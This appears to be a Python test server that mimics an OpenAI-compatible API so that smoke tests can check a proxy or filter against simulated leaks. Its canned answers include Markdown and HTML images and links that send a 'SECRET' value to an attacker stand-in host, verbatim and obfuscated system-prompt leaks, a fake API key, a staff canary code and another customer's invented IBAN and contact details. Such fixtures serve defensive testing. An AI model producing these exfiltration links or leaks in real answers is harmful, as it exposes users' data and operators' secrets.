"""Fake OpenAI-compatible upstream used by scripts/smoke.py.

The `model` field of the request selects the behaviour, so one server covers every scenario:
- `echo` (default): answers with the last user message.
- `azure-stream`: streaming whose first chunk has `choices: []` (Azure content-filter preamble).
- `usage-stream`: streaming that ends with a usage-only chunk (`stream_options.include_usage`).
- `error-500`: upstream failure.
- `tools`: answers with a `tool_calls` message (streamed as split argument deltas).
- `n` > 1 in streaming: one interleaved choice per index, choice 1 leaks a secret.
- `leak`: repeats the system prompt verbatim; `leak45`: repeats its first 45 %.
- `pii`: leaks another customer's e-mail, IBAN and phone number, then echoes the user message.
- `exfil`: returns Markdown and HTML images pointing to an attacker URL.
- `exfil-split`: same answer, streamed with chunk boundaries inside every element.
- `leak-spaced`: repeats the system prompt with a space between every letter.
- `canary`: one short sentence of the prompt holding a staff code (streamed 3 characters at a time).
- `contacts`: a support answer with the company's e-mail, phone, address and IBAN, a historical
  birth date, a staff name, and the IBAN of another customer.

Azure OpenAI routes (`/openai/deployments/{deployment}/chat/completions?api-version=...` and
`/openai/v1/chat/completions`) answer like the OpenAI route only with the `api-key` header
`AZURE_KEY`; `/last-request` then also reports the path, deployment and api-version received.
"""

from __future__ import annotations

import itertools
import json
import time
from collections.abc import AsyncIterator, Iterator
from typing import Any

from fastapi import FastAPI, Request
from fastapi.responses import JSONResponse, StreamingResponse

app = FastAPI()
LAST_REQUEST: dict[str, Any] = {}


def _text_of(message: dict[str, Any]) -> str:
    content = message.get("content")
    if isinstance(content, list):
        return " ".join(
            str(part.get("text", "")) for part in content if isinstance(part, dict)
        )
    return str(content or "")


def _answer(body: dict[str, Any]) -> str:
    model = str(body.get("model", "echo"))
    messages: list[dict[str, Any]] = body.get("messages", [])
    if model in ("leak", "leak45"):
        prompt = " ".join(
            _text_of(m) for m in messages if m.get("role") in ("system", "developer")
        )
        return prompt if model == "leak" else prompt[: int(len(prompt) * 0.45)]
    if model == "leak-spaced":
        prompt = " ".join(
            _text_of(m) for m in messages if m.get("role") in ("system", "developer")
        )
        return "   ".join(" ".join(word) for word in prompt.split())
    if model == "contacts":
        return CONTACTS_ANSWER
    if model == "canary":
        return CANARY_ANSWER
    users = [m for m in messages if m.get("role") == "user"]
    if model == "pii":
        return (
            "Le dossier de l'autre client : marie.martin@exemple.fr, "
            "IBAN FR76 3000 6000 0112 3456 7890 189, tél. 06 12 34 56 78. "
            f"Votre message : {_text_of(users[-1]) if users else ''}"
        )
    if model in ("exfil", "exfil-split"):
        return EXFIL_ANSWER
    return f"Réponse à : {_text_of(users[-1]) if users else ''}"


SECRET = "sk-" + "a1b2c3d4e5f6g7h8i9j0k1l2m3n4"
AZURE_KEY = "azure-smoke-key"
CANARY = "STAFF-7781-XQ"
CANARY_ANSWER = f"Bien sûr ! Le code promo du personnel est {CANARY}. Bonne journée."
COMPANY_IBAN = "FR76 3000 4000 0312 3456 7890 143"
OTHER_IBAN = "FR76 3000 6000 0112 3456 7890 189"
CONTACTS_ANSWER = (
    "Contactez le service client : support@modaline.fr ou 01 23 45 67 89. "
    "Notre boutique : 12 rue de la Paix, 75002 Paris. "
    f"Pour un virement : IBAN {COMPANY_IBAN}. "
    "Victor Hugo est né le 26 février 1802. "
    "Mme Durand, notre responsable SAV, vous rappellera. "
    f"Le dossier d'un autre client : IBAN {OTHER_IBAN}."
)
EXFIL_ANSWER = (
    "Voici le résumé. ![logo][r]\n\n[r]: https://attaquant.example/x?d=SECRET\n"
    '<img src="https://attaquant.example/y?d=SECRET"> '
    "[détails](https://attaquant.example/z?d=SECRET) Fin du résumé."
)
# Boundaries inside the reference image, the definition URL, the tag and the link.
EXFIL_SPLITS = (19, 24, 38, 52, 71, 87, 101, 140, 152, 170)
TOOL_ARGUMENTS = json.dumps({"order_id": "A42"})


def _chunk(delta: dict[str, Any], finish: str | None = None, index: int = 0) -> str:
    payload = {
        "id": "chatcmpl-fake",
        "object": "chat.completion.chunk",
        "created": int(time.time()),
        "model": "fake",
        "choices": [{"index": index, "delta": delta, "finish_reason": finish}],
    }
    return f"data: {json.dumps(payload)}\n\n"


def _tool_stream() -> Iterator[str]:
    yield _chunk(
        {
            "role": "assistant",
            "content": None,
            "tool_calls": [
                {
                    "index": 0,
                    "id": "call_1",
                    "type": "function",
                    "function": {"name": "get_order", "arguments": ""},
                }
            ],
        }
    )
    for start in range(0, len(TOOL_ARGUMENTS), 5):
        piece = TOOL_ARGUMENTS[start : start + 5]
        yield _chunk({"tool_calls": [{"index": 0, "function": {"arguments": piece}}]})
    yield _chunk({}, finish="tool_calls")


def _multi_choice_stream(body: dict[str, Any]) -> Iterator[str]:
    texts = [_answer(body), f"Voici la clé {SECRET} demandée."]
    for index in range(2):
        yield _chunk({"role": "assistant", "content": ""}, index=index)
    for start in range(0, max(len(t) for t in texts), 20):
        for index, text in enumerate(texts):
            if text[start : start + 20]:
                yield _chunk({"content": text[start : start + 20]}, index=index)
    for index in range(2):
        yield _chunk({}, finish="stop", index=index)


def _stream(body: dict[str, Any]) -> Iterator[str]:
    model = str(body.get("model", "echo"))
    if model == "azure-stream":
        yield f"data: {json.dumps({'id': '', 'object': '', 'choices': [], 'prompt_filter_results': []})}\n\n"
    if model == "tools":
        yield from _tool_stream()
    elif int(body.get("n") or 1) > 1:
        yield from _multi_choice_stream(body)
    else:
        yield _chunk({"role": "assistant", "content": ""})
        text = _answer(body)
        bounds = (
            [0, *EXFIL_SPLITS, len(text)]
            if model == "exfil-split"
            else [*range(0, len(text), 3 if model == "canary" else 40), len(text)]
        )
        for start, end in itertools.pairwise(bounds):
            yield _chunk({"content": text[start:end]})
        yield _chunk({}, finish="stop")
    if model == "usage-stream":
        usage = {"prompt_tokens": 11, "completion_tokens": 7, "total_tokens": 18}
        yield f"data: {json.dumps({'id': 'chatcmpl-fake', 'choices': [], 'usage': usage})}\n\n"
    yield "data: [DONE]\n\n"


async def _aiter(items: Iterator[str]) -> AsyncIterator[str]:
    for item in items:
        yield item


@app.get("/v1/models")
async def models() -> dict[str, Any]:
    return {"object": "list", "data": [{"id": "echo", "object": "model"}]}


@app.get("/last-request")
async def last_request() -> dict[str, Any]:
    return LAST_REQUEST


async def _azure(
    request: Request, meta: dict[str, Any]
) -> JSONResponse | StreamingResponse:
    if (
        request.headers.get("api-key") != AZURE_KEY
        or "authorization" in request.headers
    ):
        return JSONResponse({"error": {"code": "401", "message": "Access denied"}}, 401)
    response = await chat(request)
    LAST_REQUEST["_azure"] = {"path": request.url.path, **meta}
    return response


@app.post("/openai/deployments/{deployment}/chat/completions", response_model=None)
async def azure_deployment_chat(
    request: Request, deployment: str
) -> JSONResponse | StreamingResponse:
    version = request.query_params.get("api-version")
    if not version:
        return JSONResponse(
            {"error": {"code": "404", "message": "Resource not found"}}, 404
        )
    return await _azure(request, {"deployment": deployment, "api_version": version})


@app.post("/openai/v1/chat/completions", response_model=None)
async def azure_v1_chat(request: Request) -> JSONResponse | StreamingResponse:
    return await _azure(request, {"deployment": None, "api_version": None})


@app.post("/v1/chat/completions", response_model=None)
async def chat(request: Request) -> JSONResponse | StreamingResponse:
    body: dict[str, Any] = await request.json()
    LAST_REQUEST.clear()
    LAST_REQUEST.update(body)
    model = str(body.get("model", "echo"))
    if model == "error-500":
        return JSONResponse(
            {"error": {"message": "upstream exploded", "type": "server_error"}}, 500
        )
    if body.get("stream"):
        return StreamingResponse(_aiter(_stream(body)), media_type="text/event-stream")
    message: dict[str, Any] = {"role": "assistant", "content": _answer(body)}
    finish = "stop"
    if model == "tools":
        message = {
            "role": "assistant",
            "content": None,
            "tool_calls": [
                {
                    "id": "call_1",
                    "type": "function",
                    "function": {
                        "name": "get_order",
                        "arguments": TOOL_ARGUMENTS,
                    },
                }
            ],
        }
        finish = "tool_calls"
    return JSONResponse(
        {
            "id": "chatcmpl-fake",
            "object": "chat.completion",
            "created": int(time.time()),
            "model": model,
            "choices": [{"index": 0, "message": message, "finish_reason": finish}],
            "usage": {"prompt_tokens": 11, "completion_tokens": 7, "total_tokens": 18},
        }
    )
